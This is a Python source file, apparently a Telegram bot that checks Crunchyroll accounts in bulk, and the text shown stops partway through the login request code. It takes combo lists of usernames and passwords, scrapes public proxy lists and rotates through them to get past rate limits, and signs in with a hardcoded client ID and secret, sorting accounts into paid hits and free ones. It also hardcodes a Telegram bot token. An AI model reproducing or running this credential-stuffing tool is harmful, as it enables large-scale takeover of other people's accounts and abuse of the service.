# ============================================================
#   VOIDRA CR CHKR — V2 SABLE BUILD + PROXY SCRAPER RESTORED
#   aiohttp async engine + telegram.ext
# ============================================================

import asyncio, json, uuid, time, re, sys, io, os, sqlite3, traceback, logging, random
from datetime import datetime, timezone
from threading import Lock
from typing import Dict, Optional, List, Set, Tuple
from dataclasses import dataclass, field
from html import escape as html_escape
from urllib.parse import quote

import aiohttp

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler, MessageHandler,
    ContextTypes, filters
)
from telegram.constants import ParseMode
from telegram.error import TimedOut, Forbidden, RetryAfter, BadRequest, NetworkError

logging.basicConfig(level=logging.INFO,
                     format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ==================== CONFIG ====================
BOT_TOKEN = "8822218603:AAESNASK6Xd8ql0dh9bnSO785vZQG9IJKto"
OWNER_ID = 7734153365
CHANNEL_LINK = "https://t.me/CHKRUPDTAES"
CHANNEL_ID = -1004499540382

MAX_RETRIES = 3
MAX_RETRIES_ADMIN = 8
POST_AUTH_RETRIES = 3
DEFAULT_THREADS = 100
MAX_THREADS = 100
MAX_MASS_CHECK = 15
MAX_BULK_LINES = 100000
DB_FILE = "voidra_cr.db"
THROTTLE_INTERVAL = 3.0
PENDING_DETECT_TIMEOUT = 300
DOWNLOAD_RETRIES = 4

PROXY_TEST_CONCURRENCY = 50
PROXY_UI_UPDATE_INTERVAL = 2.0
PROXY_DB_SAVE_INTERVAL = 10.0
PROXY_DB_SAVE_BATCH = 50

TG_RATE_LIMIT = 25
TG_PER_CHAT_INTERVAL = 0.05
TG_MAX_RETRIES = 5
TG_BACKOFF_BASE = 1.0

AIOHTTP_TIMEOUT_TOTAL = 15
AIOHTTP_TIMEOUT_CONNECT = 10
PROXY_HEALTH_FAIL_THRESHOLD = 6
PROXY_HEALTH_RECOVER_INTERVAL = 60
PROXY_MAX_SCORE = 100
PROXY_MIN_SCORE = 0
PROXY_SCORE_SUCCESS_BONUS = 5
PROXY_SCORE_FAIL_PENALTY = 15
ADAPTIVE_MIN_CONCURRENCY = 8
ADAPTIVE_MAX_CONCURRENCY = MAX_THREADS
COOLDOWN_429_PAUSE = 5.0
COOLDOWN_429_TRIGGER = 4

REFILL_MAX_ROUNDS = 2
REFILL_TEST_COUNT = 1500
REFILL_TOPUP_ALIVE = 25
REFILL_TOPUP_INTERVAL = 45

PROXY_TEST_TIMEOUT_TOTAL = 45
PROXY_TEST_TIMEOUT_CONNECT = 25
PROXY_TEST_ATTEMPTS = 3
PROXY_TEST_ATTEMPT_DELAY = 1.0
PROXY_REQ_TIMEOUT_TOTAL = 25
PROXY_REQ_TIMEOUT_CONNECT = 15
AUTH_REJECT_KILL_STREAK = 2
REAPER_CONCURRENCY = 8

db_lock = Lock()
RETRYABLE_STATUS = {403, 429, 502, 503, 504}

# ==================== SCRAPER SOURCES ====================
SCRAPE_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=socks4",
    "https://www.proxy-list.download/api/v1/get?type=socks5",
    "https://proxyspace.pro/http.txt",
    "https://proxyspace.pro/https.txt",
    "https://proxyspace.pro/socks4.txt",
    "https://proxyspace.pro/socks5.txt",
    "https://openproxylist.xyz/http.txt",
    "https://openproxylist.xyz/socks4.txt",
    "https://openproxylist.xyz/socks5.txt",
]

# ==================== CRUNCHYROLL API ====================
CLIENT_ID = "rjs0ltx0dbwkliwxdzdf"
CLIENT_SECRET = "4V7rf21-UFXeZ-5XAd0X_QPwr1gu_i1s"

ANDROIDTV_UA = ("Crunchyroll/ANDROIDTV/3.65.0_22347 "
                "(Android 10; en-US; sdk_google_atv_x86)")
BROWSER_UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
              "(KHTML, like Gecko) SamsungBrowser/28.0 Chrome/130.0.0.0 "
              "Mobile Safari/537.36")
BROWSER_SEC = ('"Not?A_Brand";v="99", "Samsung Internet";v="28.0", '
               '"Chromium";v="130"')

API_BASE = "https://beta-api.crunchyroll.com"
WWW_BASE = "https://www.crunchyroll.com"

AUTH_URL       = f"{API_BASE}/auth/v1/token"
ME_URL         = f"{API_BASE}/accounts/v1/me"
MULTIPROFILE_URL = f"{API_BASE}/accounts/v1/me/multiprofile"
WWW_ME_URL     = f"{WWW_BASE}/accounts/v1/me"
BENEFITS_URL   = f"{WWW_BASE}/subs/v1/subscriptions/{{external_id}}/benefits"
SUBS_V3_URL    = f"{WWW_BASE}/subs/v3/subscriptions/{{account_id}}"

_AUTH_HEADERS = {
    "host": "beta-api.crunchyroll.com",
    "Accept": "application/json",
    "Accept-Charset": "UTF-8",
    "Accept-Encoding": "gzip",
    "Connection": "Keep-Alive",
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    "Request-Type": "SignIn",
    "User-Agent": ANDROIDTV_UA,
}
_BROWSER_HEADERS = {
    "host": "beta-api.crunchyroll.com",
    "sec-ch-ua-platform": '"Android"',
    "user-agent": BROWSER_UA,
    "accept": "application/json, text/plain, */*",
    "sec-ch-ua": BROWSER_SEC,
    "sec-ch-ua-mobile": "?1",
    "sec-fetch-site": "same-origin",
    "sec-fetch-mode": "cors",
    "sec-fetch-dest": "empty",
    "accept-encoding": "gzip, deflate, br",
    "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
    "priority": "u=1, i",
}
_BENEFITS_HEADERS = dict(_BROWSER_HEADERS, referer="https://www.crunchyroll.com/discover")
_WWW_ME_HEADERS = dict(_BROWSER_HEADERS, host="www.crunchyroll.com")

COUNTRY_MAP = {
    "US": "USA", "GB": "UK", "IN": "India", "CA": "Canada", "AU": "Australia",
    "DE": "Germany", "FR": "France", "JP": "Japan", "BR": "Brazil", "IT": "Italy",
    "ES": "Spain", "MX": "Mexico", "NL": "Netherlands", "SE": "Sweden", "PL": "Poland",
    "RU": "Russia", "TR": "Turkey", "SA": "Saudi Arabia", "KR": "South Korea",
    "PH": "Philippines", "ID": "Indonesia", "TH": "Thailand", "VN": "Vietnam",
    "AR": "Argentina", "CL": "Chile", "CO": "Colombia", "PE": "Peru",
    "ZA": "South Africa", "EG": "Egypt", "NG": "Nigeria", "AE": "UAE",
    "SG": "Singapore", "MY": "Malaysia", "PK": "Pakistan", "BD": "Bangladesh",
    "PT": "Portugal", "GR": "Greece",
}
PLAN_MAP = {
    "4": "MEGA FAN MEMBER-[cr_fan_pack]",
    "1": "FAN MEMBER-[cr_premium]",
    "6": "ULTIMATE FAN MEMBER-[cr_premium_plus]",
}

# ==================== GLOBAL STATE ====================
user_proxies: Dict[int, List[str]] = {}
user_tasks: Dict[int, Dict] = {}
user_bulk_active = {}
running_tasks: Dict[int, asyncio.Task] = {}
pending_bulk: Dict[str, Tuple[List[Tuple[str, str]], int]] = {}
pending_pasted_proxies: Dict[str, Tuple[List[str], int]] = {}
user_pending_detect: Dict[int, float] = {}
_scrape_task: Optional[asyncio.Task] = None
_scrape_status = {"running": False, "stage": "", "progress": 0, "total": 0, "alive": 0}

_aio_session: Optional[aiohttp.ClientSession] = None
_aio_session_lock: Optional[asyncio.Lock] = None
_proxy_pools: Dict[int, "ProxyPool"] = {}
_speed_trackers: Dict[int, "SpeedTracker"] = {}
_socks_sessions: Dict[str, aiohttp.ClientSession] = {}
_socks_lock: Optional[asyncio.Lock] = None

admin_ids: Set[int] = {OWNER_ID}

try:
    from aiohttp_socks import ProxyConnector
    _SOCKS_AVAILABLE = True
except Exception:
    _SOCKS_AVAILABLE = False
    logger.warning("aiohttp-socks not installed — SOCKS proxies disabled")

IP_ECHO_SERVICES = [
    ("http://httpbin.org/ip", lambda r: r.get("origin", "Unknown")),
    ("https://api.ipify.org?format=json", lambda r: r.get("ip", "Unknown")),
]
PROXY_TEST_ENDPOINTS = [
    ("https://beta-api.crunchyroll.com/auth/v1/token", {"User-Agent": "Crunchyroll/ANDROIDTV"}),
    ("http://httpbin.org/ip", {}),
    ("https://api.ipify.org?format=json", {}),
]


def _get_aio_lock() -> asyncio.Lock:
    global _aio_session_lock
    if _aio_session_lock is None:
        _aio_session_lock = asyncio.Lock()
    return _aio_session_lock


def _get_socks_lock() -> asyncio.Lock:
    global _socks_lock
    if _socks_lock is None:
        _socks_lock = asyncio.Lock()
    return _socks_lock


async def get_aio_session() -> aiohttp.ClientSession:
    global _aio_session
    if _aio_session is None or _aio_session.closed:
        async with _get_aio_lock():
            if _aio_session is None or _aio_session.closed:
                connector = aiohttp.TCPConnector(
                    limit=300, limit_per_host=60, force_close=False,
                    enable_cleanup_closed=True, ttl_dns_cache=300,
                )
                timeout = aiohttp.ClientTimeout(
                    total=AIOHTTP_TIMEOUT_TOTAL,
                    connect=AIOHTTP_TIMEOUT_CONNECT,
                    sock_read=AIOHTTP_TIMEOUT_TOTAL,
                )
                _aio_session = aiohttp.ClientSession(
                    connector=connector, timeout=timeout,
                    headers={"Accept-Encoding": "gzip, deflate"},
                )
    return _aio_session


def proxy_kind(url: str) -> str:
    low = url.lower()
    if low.startswith(("socks5://", "socks5h://", "socks4://", "socks4a://")):
        return "socks"
    return "http"


async def get_session_for_proxy(proxy_url: Optional[str]) -> aiohttp.ClientSession:
    if proxy_url and proxy_kind(proxy_url) == "socks":
        if not _SOCKS_AVAILABLE:
            raise RuntimeError("SOCKS support not installed")
        sess = _socks_sessions.get(proxy_url)
        if sess is None or sess.closed:
            async with _get_socks_lock():
                sess = _socks_sessions.get(proxy_url)
                if sess is None or sess.closed:
                    connector = ProxyConnector.from_url(
                        proxy_url,
                        limit=16, limit_per_host=16,
                        enable_cleanup_closed=True, ttl_dns_cache=300,
                    )
                    sess = aiohttp.ClientSession(
                        connector=connector,
                        timeout=aiohttp.ClientTimeout(
                            total=PROXY_REQ_TIMEOUT_TOTAL,
                            connect=PROXY_REQ_TIMEOUT_CONNECT,
                            sock_read=PROXY_REQ_TIMEOUT_TOTAL),
                        headers={"Accept-Encoding": "gzip, deflate"},
                    )
                    _socks_sessions[proxy_url] = sess
        return sess
    return await get_aio_session()


async def request_via_proxy(method: str, url: str, proxy_url: Optional[str],
                            headers=None, data=None, timeout=None):
    session = await get_session_for_proxy(proxy_url)
    if proxy_url and proxy_kind(proxy_url) == "socks":
        return session.request(method, url, headers=headers, data=data,
                               allow_redirects=False, timeout=timeout)
    return session.request(method, url, headers=headers, data=data,
                           proxy=proxy_url, allow_redirects=False, timeout=timeout)


# ==================== SCRAPER ====================
async def fetch_source(session: aiohttp.ClientSession, url: str) -> List[str]:
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as r:
            if r.status != 200:
                return []
            text = await r.text(errors='ignore')
        out = []
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            if ':' in line:
                out.append(line)
            elif re.match(r'^\d+\.\d+\.\d+\.\d+$', line):
                continue
        return out
    except Exception as e:
        logger.debug(f"scrape {url} failed: {e}")
        return []


async def scrape_all_proxies(session: aiohttp.ClientSession) -> List[str]:
    tasks = [asyncio.create_task(fetch_source(session, u)) for u in SCRAPE_SOURCES]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    raw = []
    for r in results:
        if isinstance(r, list):
            raw.extend(r)
    parsed = []
    for line in raw:
        p = parse_proxy_input(line)
        if p:
            parsed.append(p)
    return list(dict.fromkeys(parsed))


async def scrape_and_test_proxies(limit: int = REFILL_TEST_COUNT) -> List[str]:
    session = await get_aio_session()
    _scrape_status.update({"running": True, "stage": "Scraping sources...",
                            "progress": 0, "total": 0, "alive": 0})
    raw = await scrape_all_proxies(session)
    random.shuffle(raw)
    candidates = raw[:limit]
    _scrape_status.update({"stage": f"Testing {len(candidates)} proxies...",
                            "total": len(candidates), "progress": 0})
    working: List[str] = []
    sem = asyncio.Semaphore(PROXY_TEST_CONCURRENCY)
    lock = asyncio.Lock()
    tested = 0

    async def test_one(p):
        nonlocal tested
        async with sem:
            ok = await test_proxy_health(p)
            async with lock:
                tested += 1
                _scrape_status["progress"] = tested
                if ok:
                    working.append(p)
                    _scrape_status["alive"] = len(working)

    await asyncio.gather(*[asyncio.create_task(test_one(p)) for p in candidates],
                         return_exceptions=True)
    _scrape_status["stage"] = f"Done: {len(working)} alive"
    _scrape_status["running"] = False
    return working


async def live_refill_with_ui(ctx, chat_id, message_id, uid, pool: ProxyPool) -> int:
    session = await get_aio_session()
    try:
        await safe_edit_message_text(ctx.bot, chat_id, message_id,
            "🕷️ <b>Scraping fresh proxies</b>...\nTesting against Crunchyroll...",
            parse_mode=ParseMode.HTML)
    except Exception:
        pass
    raw = await scrape_all_proxies(session)
    random.shuffle(raw)
    candidates = raw[:REFILL_TEST_COUNT]
    if not candidates:
        return 0
    working = []
    sem = asyncio.Semaphore(PROXY_TEST_CONCURRENCY)
    tested = 0
    lock = asyncio.Lock()
    last_ui = 0

    async def test_one(p):
        nonlocal tested, last_ui
        async with sem:
            ok = await test_proxy_health(p)
            async with lock:
                tested += 1
                if ok:
                    working.append(p)
                now = time.monotonic()
                if now - last_ui > 3.0:
                    last_ui = now
                    try:
                        await safe_edit_message_text(ctx.bot, chat_id, message_id,
                            f"🕷️ <b>Auto-refill</b>\n\n"
                            f"Tested: {tested}/{len(candidates)}\n"
                            f"✅ Alive: {len(working)}",
                            parse_mode=ParseMode.HTML)
                    except Exception:
                        pass

    await asyncio.gather(*[asyncio.create_task(test_one(p)) for p in candidates],
                         return_exceptions=True)
    for p in working:
        await pool.add(p, alive=True)
    return len(working)


async def _background_topup_loop(uid, pool: ProxyPool, stop_ev: asyncio.Event):
    while not stop_ev.is_set():
        await asyncio.sleep(REFILL_TOPUP_INTERVAL)
        if stop_ev.is_set():
            break
        if pool.alive_count >= REFILL_TOPUP_ALIVE:
            continue
        try:
            session = await get_aio_session()
            raw = await scrape_all_proxies(session)
            random.shuffle(raw)
            cands = raw[:200]
            working = []
            sem = asyncio.Semaphore(PROXY_TEST_CONCURRENCY)

            async def t(p):
                async with sem:
                    if await test_proxy_health(p):
                        working.append(p)

            await asyncio.gather(*[asyncio.create_task(t(p)) for p in cands],
                                 return_exceptions=True)
            for p in working:
                await pool.add(p, alive=True)
            if working:
                logger.info(f"[Topup] added {len(working)} fresh proxies for uid {uid}")
        except Exception as e:
            logger.debug(f"topup error: {e}")


# ==================== TELEGRAM RATE LIMITER ====================
class TelegramRateLimiter:
    def __init__(self, rate: int = TG_RATE_LIMIT):
        self.rate = rate
        self.min_interval = 1.0 / rate
        self.last_call = 0.0
        self.lock = asyncio.Lock()
        self.chat_last: Dict[int, float] = {}

    async def acquire(self, chat_id: Optional[int] = None):
        async with self.lock:
            now = time.monotonic()
            elapsed = now - self.last_call
            if elapsed < self.min_interval:
                await asyncio.sleep(self.min_interval - elapsed)
            now = time.monotonic()
            self.last_call = now
            if chat_id is not None:
                last = self.chat_last.get(chat_id, 0.0)
                if now - last < TG_PER_CHAT_INTERVAL:
                    await asyncio.sleep(TG_PER_CHAT_INTERVAL - (now - last))
                    now = time.monotonic()
                    self.last_call = now
                self.chat_last[chat_id] = now


tg_limiter = TelegramRateLimiter()


async def safe_send_message(bot, chat_id, text, parse_mode=ParseMode.HTML, **kwargs):
    for attempt in range(TG_MAX_RETRIES):
        try:
            await tg_limiter.acquire(chat_id)
            return await bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode, **kwargs)
        except (RetryAfter, TimedOut) as e:
            retry_after = getattr(e, 'retry_after', TG_BACKOFF_BASE * (2 ** attempt))
            await asyncio.sleep(retry_after)
        except Exception as e:
            if attempt < TG_MAX_RETRIES - 1:
                await asyncio.sleep(TG_BACKOFF_BASE * (2 ** attempt))
            else:
                logger.error(f"send_message failed: {e}")
                raise


async def safe_edit_message_text(bot, chat_id, message_id, text, parse_mode=ParseMode.HTML, **kwargs):
    for attempt in range(TG_MAX_RETRIES):
        try:
            await tg_limiter.acquire(chat_id)
            return await bot.edit_message_text(chat_id=chat_id, message_id=message_id,
                                               text=text, parse_mode=parse_mode, **kwargs)
        except BadRequest as e:
            if "message is not modified" in str(e).lower():
                return None
            return None
        except (RetryAfter, TimedOut) as e:
            retry_after = getattr(e, 'retry_after', TG_BACKOFF_BASE * (2 ** attempt))
            await asyncio.sleep(retry_after)
        except Exception as e:
            if attempt < TG_MAX_RETRIES - 1:
                await asyncio.sleep(TG_BACKOFF_BASE * (2 ** attempt))
            else:
                logger.error(f"edit_message_text failed: {e}")
                raise


async def safe_reply_text(message, text, parse_mode=ParseMode.HTML, **kwargs):
    for attempt in range(TG_MAX_RETRIES):
        try:
            await tg_limiter.acquire(message.chat_id)
            return await message.reply_text(text, parse_mode=parse_mode, **kwargs)
        except (RetryAfter, TimedOut) as e:
            retry_after = getattr(e, 'retry_after', TG_BACKOFF_BASE * (2 ** attempt))
            await asyncio.sleep(retry_after)
        except Exception as e:
            if attempt < TG_MAX_RETRIES - 1:
                await asyncio.sleep(TG_BACKOFF_BASE * (2 ** attempt))
            else:
                logger.error(f"reply_text failed: {e}")
                raise


async def safe_delete_message(bot, chat_id, message_id):
    for attempt in range(TG_MAX_RETRIES):
        try:
            await tg_limiter.acquire(chat_id)
            return await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except (RetryAfter, TimedOut) as e:
            retry_after = getattr(e, 'retry_after', TG_BACKOFF_BASE * (2 ** attempt))
            await asyncio.sleep(retry_after)
        except Exception as e:
            if attempt < TG_MAX_RETRIES - 1:
                await asyncio.sleep(TG_BACKOFF_BASE * (2 ** attempt))
            else:
                logger.error(f"delete_message failed: {e}")
                raise


async def safe_send_document(bot, chat_id, document, **kwargs):
    for attempt in range(TG_MAX_RETRIES):
        try:
            await tg_limiter.acquire(chat_id)
            return await bot.send_document(chat_id=chat_id, document=document, **kwargs)
        except (RetryAfter, TimedOut) as e:
            retry_after = getattr(e, 'retry_after', TG_BACKOFF_BASE * (2 ** attempt))
            await asyncio.sleep(retry_after)
        except Exception as e:
            if attempt < TG_MAX_RETRIES - 1:
                await asyncio.sleep(TG_BACKOFF_BASE * (2 ** attempt))
            else:
                logger.error(f"send_document failed: {e}")
                raise


def escape_html(text: str) -> str:
    if not isinstance(text, str):
        text = str(text)
    return html_escape(text, quote=False)


def _write_temp_file(path: str, content: str):
    with open(path, 'w', encoding='utf-8') as f:
        f.write(content)


async def _send_and_remove(bot, chat_id, path: str, filename: str, caption: str = ""):
    try:
        with open(path, 'rb') as f:
            await safe_send_document(bot, chat_id, f, filename=filename, caption=caption)
    except Exception as e:
        logger.warning(f"Send failed ({filename}): {e}")
    finally:
        try:
            os.remove(path)
        except OSError:
            pass


class ThrottledEditor:
    def __init__(self, message, interval=THROTTLE_INTERVAL):
        self.message = message
        self.interval = interval
        self.last_update = 0
        self.last_text = ""
        self._lock = asyncio.Lock()
        self.bot = message.get_bot()

    async def edit(self, text):
        now = time.monotonic()
        if now - self.last_update < self.interval:
            return
        if text == self.last_text:
            return
        async with self._lock:
            if time.monotonic() - self.last_update < self.interval:
                return
            if text == self.last_text:
                return
            try:
                await safe_edit_message_text(self.bot, self.message.chat_id,
                                             self.message.message_id, text,
                                             parse_mode=ParseMode.HTML)
                self.last_update = time.monotonic()
                self.last_text = text
            except Exception:
                pass


# ==================== PROXY POOL ====================
class ProxyEntry:
    __slots__ = ("url", "score", "consecutive_fails", "total_reqs", "total_fails",
                 "last_used", "last_fail_time", "dead", "permanently_dead",
                 "permanent_reason", "auth_reject_streak", "_lock")

    def __init__(self, url: str):
        self.url = url
        self.score = float(PROXY_MAX_SCORE)
        self.consecutive_fails = 0
        self.total_reqs = 0
        self.total_fails = 0
        self.last_used = 0.0
        self.last_fail_time = 0.0
        self.dead = False
        self.permanently_dead = False
        self.permanent_reason = ""
        self.auth_reject_streak = 0
        self._lock = asyncio.Lock()


class ProxyPool:
    def __init__(self, proxies: List[str], owner_uid: int):
        self.entries: List[ProxyEntry] = [ProxyEntry(u) for u in dict.fromkeys(proxies)]
        self._by_url: Dict[str, ProxyEntry] = {e.url: e for e in self.entries}
        self._lock = asyncio.Lock()
        self._rr_idx = 0
        self._reaper_task: Optional[asyncio.Task] = None
        self._stop = False
        self.owner_uid = owner_uid

    @property
    def alive_count(self) -> int:
        return sum(1 for e in self.entries if not e.dead)

    async def add(self, url: str, alive: bool = False):
        async with self._lock:
            existing = self._by_url.get(url)
            if existing is not None:
                if alive:
                    existing.dead = False
                    existing.permanently_dead = False
                    existing.permanent_reason = ""
                    existing.consecutive_fails = 0
                return
            entry = ProxyEntry(url)
            if alive:
                entry.dead = False
                entry.score = PROXY_MAX_SCORE
            self.entries.append(entry)
            self._by_url[url] = entry

    async def clear(self):
        async with self._lock:
            self.entries.clear()
            self._by_url.clear()
            self._rr_idx = 0

    async def get(self) -> Optional[str]:
        async with self._lock:
            best = None
            now = time.monotonic()
            for e in self.entries:
                if e.dead or e.permanently_dead:
                    continue
                if best is None or (-e.score, e.last_used) < (-best.score, best.last_used):
                    best = e
            if best is None:
                return None
            best.last_used = now
            return best.url

    def _find_entry(self, url: str) -> Optional[ProxyEntry]:
        return self._by_url.get(url)

    async def report_success(self, url: str):
        async with self._lock:
            e = self._find_entry(url)
            if not e:
                return
            e.total_reqs += 1
            e.consecutive_fails = 0
            e.auth_reject_streak = 0
            e.score = min(PROXY_MAX_SCORE, e.score + PROXY_SCORE_SUCCESS_BONUS)
            e.dead = False

    async def report_auth_reject(self, url: str, reason: str = ""):
        async with self._lock:
            e = self._find_entry(url)
            if not e:
                return
            e.auth_reject_streak += 1
            e.consecutive_fails += 1
            e.total_fails += 1
            e.score = max(PROXY_MIN_SCORE, e.score - PROXY_SCORE_FAIL_PENALTY)
            e.last_fail_time = time.monotonic()
            if e.auth_reject_streak >= AUTH_REJECT_KILL_STREAK:
                e.permanently_dead = True
                e.permanent_reason = reason or "407 auth rejected"
                e.dead = True
                e.consecutive_fails = 0

    async def report_failure(self, url: str):
        async with self._lock:
            e = self._find_entry(url)
            if not e:
                return
            e.total_reqs += 1
            e.total_fails += 1
            e.consecutive_fails += 1
            e.score = max(PROXY_MIN_SCORE, e.score - PROXY_SCORE_FAIL_PENALTY)
            e.last_fail_time = time.monotonic()
            if (e.consecutive_fails >= PROXY_HEALTH_FAIL_THRESHOLD
                    and e.score <= 25):
                e.dead = True

    async def all_dead(self) -> bool:
        async with self._lock:
            live = [e for e in self.entries if not e.permanently_dead]
            if not live:
                return True
            return all(e.dead for e in live)

    async def snapshot(self) -> Dict[str, int]:
        async with self._lock:
            total = len(self.entries)
            perm = sum(1 for e in self.entries if e.permanently_dead)
            dead = sum(1 for e in self.entries if e.dead and not e.permanently_dead)
            healthy = sum(1 for e in self.entries if not e.dead and not e.permanently_dead and e.score >= 50)
            recovering = sum(1 for e in self.entries if not e.dead and not e.permanently_dead and e.score < 50)
            return {"total": total, "alive": total - dead - perm, "dead": dead,
                    "healthy": healthy, "recovering": recovering, "permanent": perm}

    async def start_reaper(self):
        if self._reaper_task and not self._reaper_task.done():
            return
        self._stop = False
        self._reaper_task = asyncio.create_task(self._reaper_loop())

    async def stop_reaper(self):
        self._stop = True
        if self._reaper_task:
            self._reaper_task.cancel()
            try:
                await self._reaper_task
            except asyncio.CancelledError:
                pass

    async def _reaper_loop(self):
        session = await get_aio_session()
        while not self._stop:
            await asyncio.sleep(PROXY_HEALTH_RECOVER_INTERVAL)
            if self._stop:
                break
            async with self._lock:
                dead_urls = [e.url for e in self.entries
                             if e.dead and not e.permanently_dead]
            sem = asyncio.Semaphore(REAPER_CONCURRENCY)
            revived = []

            async def _retest(url):
                async with sem:
                    if self._stop:
                        return
                    return url, await _raw_proxy_test(session, url)

            for fut in asyncio.as_completed([asyncio.ensure_future(_retest(u)) for u in dead_urls]):
                try:
                    url, ok = await fut
                except Exception:
                    continue
                if ok:
                    async with self._lock:
                        e = self._find_entry(url)
                        if e:
                            e.dead = False
                            e.consecutive_fails = 0
                            e.auth_reject_streak = 0
                            e.score = max(30.0, e.score + 20)
                    revived.append(url)
            if revived:
                logger.info(f"[ProxyPool] reaper revived {len(revived)} dead proxies")


async def get_proxy_pool(uid: int) -> ProxyPool:
    proxies = get_effective_proxies(uid)
    pool = _proxy_pools.get(uid)
    if pool is None or len(pool.entries) != len(proxies):
        if pool:
            await pool.stop_reaper()
        pool = ProxyPool(proxies, uid)
        _proxy_pools[uid] = pool
        await pool.start_reaper()
    return pool


# ==================== SPEED TRACKER ====================
@dataclass
class SpeedTracker:
    start_time: float = field(default_factory=time.monotonic)
    completed: int = 0
    hits: int = 0
    frees: int = 0
    fails: int = 0
    pfails: int = 0
    requeues: int = 0
    latencies: List[float] = field(default_factory=list)

    def record(self, status: str, latency: float):
        self.completed += 1
        if status == 'HIT':
            self.hits += 1
        elif status == 'FREE':
            self.frees += 1
        elif status == 'PROXY_FAIL':
            self.pfails += 1
        else:
            self.fails += 1
        self.latencies.append(latency)
        if len(self.latencies) > 200:
            self.latencies = self.latencies[-200:]

    def record_requeue(self):
        self.requeues += 1

    def summary(self) -> str:
        elapsed = max(0.001, time.monotonic() - self.start_time)
        cps = self.completed / elapsed
        avg_lat = (sum(self.latencies) / len(self.latencies)) if self.latencies else 0
        return (f"⚡ <b>Speed Report</b>\n\n"
                f"⏱️ Elapsed: {elapsed:.1f}s\n"
                f"📦 Done: {self.completed}\n"
                f"⚡ Rate: <b>{cps:.1f} combos/sec</b>\n"
                f"⏳ Avg latency: {avg_lat:.2f}s\n"
                f"🔄 Requeues: {self.requeues}\n\n"
                f"✅ Hits: {self.hits}\n"
                f"❎ Free: {self.frees}\n"
                f"❌ Fail: {self.fails}\n"
                f"🔴 ProxyFail: {self.pfails}")


# ==================== ERRORS ====================
TRANSIENT_ERRORS = [
    "No token/id", "No token", "No subscription", "subscription.not_found",
    "Failed to get", "timeout", "Connection reset", "Internal Server Error",
    "Service Unavailable", "Bad Gateway", "Gateway Timeout",
]
PROXY_ERR_KW = ["Retries exhausted", "Proxy error", "Connection error", "Timeout",
                "Failed after", "Proxy exhausted", "All proxies exhausted",
                "No healthy proxy", "proxy dead", "ClientConnectorError",
                "ClientProxyConnectionError", "ServerDisconnectedError"]


def is_transient_error(error_msg: str) -> bool:
    if not error_msg:
        return False
    error_lower = error_msg.lower()
    return any(te.lower() in error_lower for te in TRANSIENT_ERRORS)


def is_proxy_error(msg) -> bool:
    if not msg:
        return False
    s = str(msg)
    return any(k.lower() in s.lower() for k in PROXY_ERR_KW)


# ==================== CRUNCHYROLL CLIENT ====================
class CrunchyrollClient:
    def __init__(self, username, password, pool: Optional[ProxyPool],
                 max_retries=MAX_RETRIES, post_auth_retries=POST_AUTH_RETRIES):
        self.username = username
        self.password = password
        self.pool = pool
        self.max_retries = max_retries
        self.post_auth_retries = post_auth_retries
        self.device_id = str(uuid.uuid4())
        self.etp_id = str(uuid.uuid4())
        self.access_token = None
        self.account_id = None
        self.external_id = None
        self.crunchy_username = None
        self.proxy_rotations = 0
        self._stop = False

    def stop(self):
        self._stop = True

    async def _req(self, method, url, headers, data=None, use_proxy=True):
        if self._stop:
            return None, "Stopped"
        session = await get_aio_session()

        if use_proxy and self.pool is not None:
            proxy_tries = 0
            last_err = None
            while proxy_tries < self.max_retries and not self._stop:
                proxy_url = await self.pool.get()
                if proxy_url is None:
                    return None, "No healthy proxy"
                try:
                    async with await request_via_proxy(
                            method, url, proxy_url, headers=headers, data=data,
                            timeout=aiohttp.ClientTimeout(
                                total=PROXY_REQ_TIMEOUT_TOTAL,
                                connect=PROXY_REQ_TIMEOUT_CONNECT,
                                sock_read=PROXY_REQ_TIMEOUT_TOTAL)) as resp:
                        text = await resp.text()
                        if resp.status == 407:
                            self.proxy_rotations += 1
                            await self.pool.report_auth_reject(proxy_url, "407")
                            last_err = "HTTP 407"
                            proxy_tries += 1
                            continue
                        if resp.status in RETRYABLE_STATUS:
                            self.proxy_rotations += 1
                            await self.pool.report_failure(proxy_url)
                            last_err = f"HTTP {resp.status}"
                            proxy_tries += 1
                            continue
                        await self.pool.report_success(proxy_url)
                        return text, None
                except asyncio.TimeoutError:
                    self.proxy_rotations += 1
                    await self.pool.report_failure(proxy_url)
